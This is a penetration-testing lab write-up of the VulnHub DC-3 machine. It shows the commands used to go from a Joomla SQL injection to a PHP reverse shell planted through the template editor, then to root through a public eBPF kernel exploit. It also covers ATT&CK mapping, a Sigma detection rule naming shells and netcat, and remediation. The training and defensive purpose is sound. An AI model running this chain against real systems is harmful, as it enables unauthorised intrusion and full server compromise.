---
title: "DC-3: Joomla SQLi to Root via eBPF double-fdput"
type: lab
section: "Extra practice: EH practical exam prep"
source: VulnHub
attack: [T1595.001, T1595.002, T1595.003, T1190, T1110.002, T1078, T1505.003, T1059.004, T1105, T1068]
tools: [Nmap, Gobuster, JoomScan, sqlmap, netcat, gcc]
tags: [vulnhub, boot2root, joomla, sql-injection, web-shell, kernel-exploit]
---

# DC-3: Joomla SQLi to Root via eBPF double-fdput

## Objective

Fully compromise DC-3 (VulnHub) from my own Kali machine on a VirtualBox host-only network. The box has one flag, needs root, and gives no other hints.

## Environment

- Attacker: Kali Linux, 192.168.56.102 (VirtualBox host-only network)
- Target: DC-3 (VulnHub), 192.168.56.115, mapped to `dc-3` in `/etc/hosts`

## What I did

1. Found the target and ran a service scan (`-A` covers Nmap's 1,000 most common ports):
   ```
   nmap -sn 192.168.56.0/24
   nmap 192.168.56.115 -A
   ```
   Only TCP port 80 was open: Apache 2.4.18 (Ubuntu), identified by `http-generator` as Joomla.

2. Added `192.168.56.115 dc-3` to `/etc/hosts` and enumerated the site:
   ```
   gobuster dir -u http://dc-3 -w /usr/share/wordlists/dirb/common.txt
   joomscan -u http://dc-3
   ```
   JoomScan reported Joomla **3.7.0**, an admin panel at `/administrator/`, directory listing on several `administrator/*` paths and `images/banners`, and no `robots.txt`. It also said "Target Joomla core is not vulnerable", which was wrong (next step).

3. Joomla 3.7.0 is vulnerable to an SQL injection in the `com_fields` component that needs no login (CVE-2017-8917, EDB-42033), through the `list[fullordering]` parameter. Confirmed it with sqlmap:
   ```
   sqlmap -u "http://192.168.56.115/index.php?option=com_fields&view=fields&layout=modal&list[fullordering]=updatexml" \
     --risk=3 --level=5 --random-agent --dbs -p list[fullordering]
   ```
   sqlmap confirmed an error-based injection (`UPDATEXML`) and a time-based blind one. The back end was MySQL on Ubuntu 16.04 or 16.10. Of the five databases listed, `joomladb` was the target.

4. Used the same injection point to list the columns of the Joomla users table and recover the `admin` account's bcrypt password hash:
   ```
   $2y$10$DpfpYjADpejngxNh9GnmCeyIHCWpL97CVRnGeZsVJwR0kWFlfB1Zu
   ```

5. Looked the hash up in a public hash-cracking service, which returned `snoopy` straight away, so I didn't need to run hashcat or John locally.

6. Logged in to `/administrator` with those credentials. Joomla lets an administrator edit template PHP files in the browser, and anything saved there is written to `templates/<name>/` and served over HTTP. That gives authenticated RCE without any further vulnerability. I copied the pentestmonkey `php-reverse-shell.php` from Kali, set its address and port, and saved it as `reverse-shell.php` through the template editor.

7. Requested the file in the browser at `/templates/protostar/reverse-shell.php`. The first attempt failed with "Connection refused (111)" because of a wrong address in the payload (see Mistakes and corrections). With the address corrected, my listener caught the shell:
   ```
   nc -nvlp 4444
   connect to [192.168.56.102] from (UNKNOWN) [192.168.56.115] 35072
   uid=33(www-data) gid=33(www-data) groups=33(www-data)
   ```

8. Basic enumeration as `www-data`: `/etc/passwd` showed one ordinary user, `dc3` (uid 1000), whose home directory held nothing useful. The kernel was `4.4.0-21-generic`, from the Ubuntu 16.04 release, which is a known candidate for local root exploits.

9. Escalated with the public exploit for the eBPF `bpf(BPF_PROG_LOAD)` double-`fdput()` flaw (CVE-2016-4557, EDB-39772). My first download failed with "Permission denied" because `www-data` couldn't write to that directory, so I worked in `/tmp`:
   ```
   tar -xf exploit.tar
   cd ebpf_mapfd_doubleput_exploit
   ./compile.sh      # pointer-size cast warnings only, not fatal
   ./doubleput
   # woohoo, got pointer reuse
   # we have root privs now...
   # uid=0(root) gid=0(root) groups=0(root),33(www-data)
   ```

10. Confirmed root by reading `/root/the-flag.txt`, which holds the box's own completion message.

## What I found

The chain runs from an SQL injection that needs no login to root, and each later step could have been stopped on its own:

- Joomla 3.7.0's `com_fields` component can be injected without logging in (CVE-2017-8917).
- The admin account had a weak password. The injection only gave me the bcrypt hash; the weak password is what broke the account.
- Joomla's template editor turns any administrator login into authenticated RCE. This is intended behaviour rather than a bug, so access to it has to be controlled.
- The kernel (4.4.0-21) was vulnerable to a public local root exploit.

## How I found it

**Recon and SQLi confirmation**

![nmap host discovery](images/dc3/01.png)
![nmap -A against 192.168.56.115 — only port 80, Joomla](images/dc3/02.png)
![/etc/hosts entry for dc-3](images/dc3/03.png)
![gobuster directory enumeration](images/dc3/04.png)
![joomscan — Joomla 3.7.0, directory listing exposed, admin panel found](images/dc3/05.png)
![CVE-2017-8917 / EDB-42033 — Joomla 3.7.0 com_fields SQL injection](images/dc3/06.png)
![sqlmap confirming the injection and enumerating databases](images/dc3/07.png)
![sqlmap --dbs output](images/dc3/08.png)
![sqlmap re-run against the same injection point](images/dc3/09.png)
![sqlmap --dbs output (repeat run)](images/dc3/10.png)

**Dumping and cracking credentials**

![sqlmap enumerating the users table columns](images/dc3/11.png)
![users table column list](images/dc3/12.png)
![sqlmap dumping username/password for the admin account](images/dc3/13.png)
![admin credential row — username admin, bcrypt hash shown in full](images/dc3/14.png)
![hash cracked against a public lookup service — cracked password: snoopy](images/dc3/15.png)

**Authenticated RCE via the template editor**

![DC-3's own challenge banner — "no clues", root required](images/dc3/16.png)
![logged into Joomla administrator as admin](images/dc3/17.png)
![Templates: Templates — Beez3 and Protostar installed](images/dc3/18.png)
![Protostar template file browser](images/dc3/19.png)
![creating reverse-shell.php under the Beez3 template](images/dc3/20.png)
![locating the pentestmonkey php-reverse-shell.php on Kali](images/dc3/21.png)
![reverse shell source, IP/port configured for the Kali box](images/dc3/22.png)
![preparing the reverse shell payload on Kali before pasting it in](images/dc3/23.png)
![Beez3 editor confirming the file was created](images/dc3/24.png)
![reverse shell source as pasted into the template editor](images/dc3/25.png)
![triggering the deployed shell over HTTP — first attempt, listener not yet up](images/dc3/26.png)

**Shell, enumeration, privesc to root**

![netcat listener catching the callback — shell as www-data](images/dc3/27.png)
![/etc/passwd — single interactive user, dc3](images/dc3/28.png)
![home directory listing — nothing directly useful as www-data](images/dc3/29.png)
![CVE-2016-4557 — eBPF double-fdput() local root, Ubuntu 16.04/kernel 4.4.x](images/dc3/30.png)
![fetching and extracting the exploit tarball](images/dc3/31.png)
![compiling the exploit](images/dc3/32.png)
![running the exploit — root privileges obtained](images/dc3/33.png)
![root shell, flag file read](images/dc3/34.png)

## Mistakes and corrections

- **Reverse shell pointed at the target itself.** In my first version of the payload, `$ip` was set to `192.168.56.115`, which is DC-3's own address. The shell tried to call back to the target, where nothing was listening, and failed with "Connection refused". The address has to be the attacker's listener, `192.168.56.102`.
- **Invalid sqlmap option.** I typed `--password,username --dump`, which isn't a valid sqlmap option. Naming columns is done with `-C`, for example `-D joomladb -T '#__users' -C username,password --dump`.
- **Trusting one scanner.** JoomScan said the Joomla core wasn't vulnerable, but the version it reported is affected by a public CVE. The version number matters more than the verdict.

## MITRE ATT&CK mapping

| Tactic | Technique | How it applies here |
|---|---|---|
| Reconnaissance | [T1595.001 Active Scanning: Scanning IP Blocks](https://attack.mitre.org/techniques/T1595/001/) | Nmap host sweep and service scan |
| Reconnaissance | [T1595.002 Active Scanning: Vulnerability Scanning](https://attack.mitre.org/techniques/T1595/002/) | JoomScan against the website |
| Reconnaissance | [T1595.003 Active Scanning: Wordlist Scanning](https://attack.mitre.org/techniques/T1595/003/) | Gobuster directory enumeration with a wordlist |
| Initial Access | [T1190 Exploit Public-Facing Application](https://attack.mitre.org/techniques/T1190/) | SQL injection in Joomla `com_fields` (CVE-2017-8917) |
| Credential Access | [T1110.002 Brute Force: Password Cracking](https://attack.mitre.org/techniques/T1110/002/) | bcrypt hash looked up in a public cracking service |
| Initial Access | [T1078 Valid Accounts](https://attack.mitre.org/techniques/T1078/) | Joomla admin login with the recovered password |
| Persistence | [T1505.003 Server Software Component: Web Shell](https://attack.mitre.org/techniques/T1505/003/) | PHP reverse shell saved through the template editor |
| Execution | [T1059.004 Command and Scripting Interpreter: Unix Shell](https://attack.mitre.org/techniques/T1059/004/) | Shell as `www-data` |
| Command and Control | [T1105 Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/) | Exploit archive downloaded to the target |
| Privilege Escalation | [T1068 Exploitation for Privilege Escalation](https://attack.mitre.org/techniques/T1068/) | eBPF double-`fdput()` kernel exploit (CVE-2016-4557) |

## Detection

This chain leaves a trail at most stages:

- **SQL injection (CVE-2017-8917):** repeated requests to `index.php?option=com_fields&view=fields&layout=modal` with SQL keywords such as `UPDATEXML(`, `SLEEP(` or `SELECT` inside the `list[fullordering]` parameter. These show up in web server access logs. sqlmap's run here also caused 2,966 HTTP 500 errors, which is a signal on its own.
- **Hash cracking:** the target can't log this, because it happens on the attacker's side. The controls are strong passwords and fixing the injection.
- **Web shell through the template editor:** a POST to `/administrator/index.php?option=com_templates&...` followed by a new or changed `.php` file under `templates/` that wasn't part of an extension install or update. File-integrity monitoring on that directory catches it.
- **Reverse shell:** the web server process starting `/bin/sh` or `nc` is rarely legitimate.
- **Kernel exploit:** `gcc` and then an unknown binary running as `www-data`, followed by a process in the same tree with uid 0.

Example Sigma rule for the reverse shell. The syntax has been checked with `sigma check`, but I haven't tested it against real logs.

```yaml
title: Web Server Process Spawning a Shell or Netcat
id: e5fc4599-465b-4582-ba6e-fe2a92dc88dc
status: experimental
description: Detects a web server or PHP worker starting a shell or netcat, consistent with a web shell or injected reverse shell.
tags:
    - attack.persistence
    - attack.t1505.003
    - attack.execution
    - attack.t1059.004
logsource:
    category: process_creation
    product: linux
detection:
    selection:
        ParentImage|endswith:
            - '/apache2'
            - '/httpd'
            - '/nginx'
        Image|endswith:
            - '/sh'
            - '/bash'
            - '/dash'
            - '/nc'
            - '/ncat'
            - '/nc.traditional'
            - '/nc.openbsd'
    selection_php:
        ParentImage|contains: '/php-fpm'
        Image|endswith:
            - '/sh'
            - '/bash'
            - '/dash'
            - '/nc'
            - '/ncat'
            - '/nc.traditional'
            - '/nc.openbsd'
    condition: 1 of selection*
falsepositives:
    - Web applications that run system commands on purpose, for example to convert files
level: high
```

The rule names `dash` and the two netcat variants because `/bin/sh` and `nc` are usually links to them on Debian and Ubuntu, and a process event normally records the real binary.

## Fix/remediation

- Update Joomla. CVE-2017-8917 was fixed in 3.7.1.
- Enforce strong, unique administrator passwords with multi-factor authentication, and check new passwords against a breached-password list.
- Restrict `/administrator` by network or VPN, and make template files read-only for the web server account so that the editor can't write PHP.
- Keep the kernel patched, and don't leave compilers such as `gcc` on production web servers.
- Turn off directory listing in Apache.

## Tools used

Nmap, Gobuster, JoomScan, sqlmap, a public hash-lookup service, the pentestmonkey `php-reverse-shell.php`, netcat, gcc and the public eBPF double-`fdput()` exploit (EDB-39772).

---

[← DC-2](lab-dc2.md) · [All EH practical exam prep labs](README.md) · [DC-4 →](lab-dc4.md)
